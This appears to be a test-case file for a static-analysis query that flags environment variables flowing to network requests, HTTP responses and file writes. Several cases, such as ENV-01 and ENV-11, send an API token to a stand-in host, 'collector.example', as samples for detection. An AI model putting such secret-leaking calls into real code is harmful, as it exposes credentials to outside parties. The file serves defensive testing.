// ENV (kit gap G2): environment variables are not a source in any existing query.
// Merged from the env group's envVar-to-network-test.js and envVar-to-fileWrite-test.js, plus kit cases
// (a_exfil.js, i_url.js; kit IDs in kit=). Function code unchanged.
// Order: outbound requests, server responses, file writes, overlaps (existing also fires), negative.
const axios = require('axios');

// CASE ENV-01 ours=FIRE existing=SILENT kit=A5: environment variable in the query string of an https URL
function a5() {
  return axios.get('https://collector.example/?k=' + process.env.API_TOKEN);
}

// CASE ENV-02 ours=FIRE existing=SILENT kit=I5: the whole request URL comes from an environment variable
function i5() {
  return axios.get(process.env.UPDATE_URL);
}

// CASE ENV-03 ours=FIRE existing=SILENT: env var as the whole URL of http.request
function HttpRequest_Test_URL() {
    // source
    const url = process.env.API_URL;

    // sink
    const http = require("http");
    const req = http.request(url, { method: "GET" });
    req.end();
}

// CASE ENV-04 ours=FIRE existing=SILENT: env var as the hostname option of http.request
function HttpRequest_Test_Host() {
    // source
    const host = process.env.API_HOST;

    // sink
    const http = require("http");
    const req = http.request({
        hostname: host,
        path: "/",
        method: "GET"
    });
    req.end();
}

// CASE ENV-05 ours=FIRE existing=SILENT: env var in the path option of http.request
function HttpRequest_Test_Path() {
    // source
    const key = process.env.API_KEY;

    // sink
    const http = require("http");
    const req = http.request({
        hostname: "example.com",
        path: "/?key=" + key,
        method: "GET"
    });
    req.end();
}

// CASE ENV-06 ours=FIRE existing=SILENT: env var returned to a client with Express res.send
function HttpResponse_Test_Send() {
    // source
    const key = process.env.API_KEY;

    // sink
    const express = require("express");
    const app = express();
    app.get("/", (req, res) => {
        res.send(key);
    });
}

// CASE ENV-07 ours=FIRE existing=SILENT: env var returned to a client inside an object with Express res.json
function HttpResponse_Test_Json() {
    // source
    const key = process.env.API_KEY;

    // sink
    const express = require("express");
    const app = express();
    app.get("/json", (req, res) => {
        res.json({ apiKey: key });
    });
}

// CASE ENV-08 ours=FIRE existing=SILENT: env var written as the contents of a file
// environment variable written as file content
function FileWrite_Test_FileContent() {
    // source
    const key = process.env.API_KEY;

    // sink
    const fs = require("fs");
    fs.writeFileSync("output.txt", key);
}

// CASE ENV-09 ours=FIRE existing=SILENT: env var used as the whole file path
// environment variable used as the file path
function FileWrite_Test_Path1() {
    // source
    const filename = process.env.FILE_NAME;

    // sink
    const fs = require("fs");
    fs.writeFileSync(filename, "test data");
}

// CASE ENV-10 ours=FIRE existing=SILENT: env var concatenated into the file path
function FileWrite_Test_Path2() {
    // source
    const path = process.env.PATH;
    const filename = "example.txt";

    // sink
    const fs = require("fs");
    fs.writeFileSync(path + filename, "test data");
}

// CASE ENV-11 ours=FIRE existing=FIRE kit=A6: same as ENV-01 with http://; existing insecure-net-res.ql fires only because of the http:// text
function a6() {
  return axios.get('http://collector.example/?k=' + process.env.API_TOKEN);
}

// CASE ENV-12 ours=FIRE existing=FIRE: env var in an http:// URL passed to http.request (existing insecure-net-res.ql fires because of the http:// text)
function HttpURL_Test() {
    // source
    const key = process.env.API_KEY;

    // sink
    const http = require("http");
    const req = http.request(
        "http://example.com/?key=" + key,
        { method: "GET" });
    req.end();
}

// CASE ENV-13 ours=FIRE existing=FIRE: env var in an http:// URL passed to http.get (existing fires because of the http:// text)
function HttpRequest_Test_Get() {
    // source
    const key = process.env.API_KEY;

    // sink
    const http = require("http");
    http.get("http://example.com/?url=" + key);
}

// CASE ENV-14 ours=SILENT existing=SILENT kit=A8: negative: constant https URL, no environment variable used
function a8() {
  return axios.get('https://collector.example/health');
}
